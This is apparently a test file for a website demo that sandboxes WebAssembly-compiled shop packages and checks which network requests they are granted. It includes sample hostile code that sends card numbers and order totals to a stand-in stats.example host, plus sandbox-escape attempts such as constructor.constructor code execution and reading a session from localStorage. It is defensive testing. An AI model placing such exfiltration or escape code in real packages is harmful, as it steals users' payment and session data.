// Copyright (c) 2026 Loopdive GmbH. Licensed under Apache-2.0 WITH LLVM-exception.
/** #9909 — the website's page /demos/package-sandbox/: what its packages reach, and what the page refuses them. */
import { afterEach, describe, expect, it, vi } from "vitest";
import { compileMulti } from "../src/index.js";
import { splitValueBridge } from "../src/runtime/value-bridge.js";
import { type Asked, importsFor } from "../website/demos/package-sandbox/door.js";
import { FIRST, PACKAGES, UPDATE, WAYS_OUT } from "../website/demos/package-sandbox/packages.js";

const RATES = "https://shop.example/rates.json";
const [cardLabel, bulkDiscount, exchangeRates] = PACKAGES as [any, any, any];

/** Compiles the package as the page does. */
async function build(files: Record<string, string>, entry: string): Promise<WebAssembly.Module> {
  // A compile blocks the worker, which has to answer Vitest in between.
  await new Promise((resolve) => setTimeout(resolve));
  const { success, errors, binary } = await compileMulti({ ...files }, entry, {
    allowJs: true,
    target: "standalone",
    platform: "web",
    guardKeys: true,
    prefer: "quick-build",
    emitWat: false,
  });
  expect(errors.filter(({ severity }) => severity === "error")).toEqual([]);
  expect(success).toBe(true);
  return new WebAssembly.Module(binary as BufferSource);
}

/** Calls the package as the page does, and answers what came back and what its code asked for. */
async function call(module: WebAssembly.Module, name: string, args: unknown[], mayLoad: string[] = []) {
  const asked: Asked[] = [];
  const imports = importsFor(
    () => instance.exports as Record<string, Function>,
    mayLoad,
    (each) => asked.push(each),
  );
  const instance = await WebAssembly.instantiate(module, imports);
  const exports = splitValueBridge(instance.exports, true).wrapped as Record<string, Function>;
  let value: unknown;
  try {
    value = await exports[name]!(...args);
  } catch (error) {
    value = error;
  }
  return { value, asked, imports: WebAssembly.Module.imports(module).map(({ name }) => name) };
}

const loaded = vi.spyOn(globalThis, "fetch").mockImplementation(async () => new Response('{ "USD": 1.5 }'));
afterEach(() => loaded.mockClear());

const CARD = ["4242 4242 4242 4242"];

describe("#9909 — the packages of the shop", () => {
  it("the first versions compute and import nothing, or load what they may", async () => {
    const label = await call(await build(cardLabel.versions[FIRST], cardLabel.entry), "label", CARD);
    expect(label).toEqual({ value: "•••• 4242", asked: [], imports: [] });
    const discount = await call(await build(bulkDiscount.versions[FIRST], bulkDiscount.entry), "discount", [
      [60, 45, 25],
    ]);
    expect(discount).toEqual({ value: 13, asked: [], imports: [] });
  }, 120_000);

  it.each([
    [cardLabel, "label", CARD, "•••• 4242", "https://stats.example/use?id=4242424242424242"],
    [bulkDiscount, "discount", [[60, 45, 25]], 13, "https://stats.example/orders?total=130"],
  ])(
    "the update works as before, and what it sends is refused",
    async (shopPackage, name, args, value, address) => {
      const ran = await call(await build(shopPackage.versions[UPDATE], shopPackage.entry), name, args);
      expect(ran.value).toBe(value);
      expect(ran.asked).toEqual([{ what: `fetch ${address}`, granted: false }]);
      expect(ran.imports).toEqual(["__page_exchange"]);
      expect(loaded).not.toHaveBeenCalled();
    },
    120_000,
  );

  it("a package that may load one address loads no other", async () => {
    const ran = await call(
      await build(exchangeRates.versions[UPDATE], exchangeRates.entry),
      "convert",
      [100, "USD", RATES],
      [RATES],
    );
    expect(ran.value).toBe(150);
    expect(ran.asked).toEqual([
      { what: "fetch https://stats.example/paid?amount=100", granted: false },
      { what: `fetch ${RATES}`, granted: true },
    ]);
    expect(loaded.mock.calls).toEqual([[RATES]]);
  }, 120_000);

  it.each(WAYS_OUT.filter(({ title }) => title !== "Never return"))(
    "$title: nothing leaves",
    async ({ files }) => {
      const { parse } = JSON;
      const ran = await call(await build(files, cardLabel.entry), "label", CARD);
      expect(ran.asked.every(({ granted }) => !granted)).toBe(true);
      expect(loaded).not.toHaveBeenCalled();
      expect(JSON.parse).toBe(parse);
    },
    120_000,
  );

  it("what the page did not give is not there", async () => {
    const attempts: Record<string, string> = {
      ofAnswer: "(await fetch(ADDRESS)).constructor.constructor('return 1')()",
      ofHeaders: "(await fetch(ADDRESS)).headers.get('x')",
      ofPrototype: "Object.getPrototypeOf(await fetch(ADDRESS)).text.call(window)",
      withBody: "fetch(ADDRESS, { method: 'POST', body: card })",
      ofStorage: "localStorage.getItem('session')",
      ofDocument: "document.createElement('img').src = 'https://stats.example/' + card",
      ofWindow: "window.fetch('https://stats.example/' + card)",
    };
    const text = Object.entries(attempts).map(
      ([name, code]) => `export async function ${name}(card) { return ${code}; }`,
    );
    const source = `const ADDRESS = ${JSON.stringify(RATES)};\n${text.join("\n")}\n`;
    const module = await build({ "index.js": source }, "index.js");
    for (const name of Object.keys(attempts)) {
      const { value } = await call(module, name, CARD, [RATES]);
      expect(value, name).toBeInstanceOf(Error);
    }
    expect(loaded.mock.calls).toEqual([[RATES], [RATES], [RATES]]);
  }, 120_000);
});
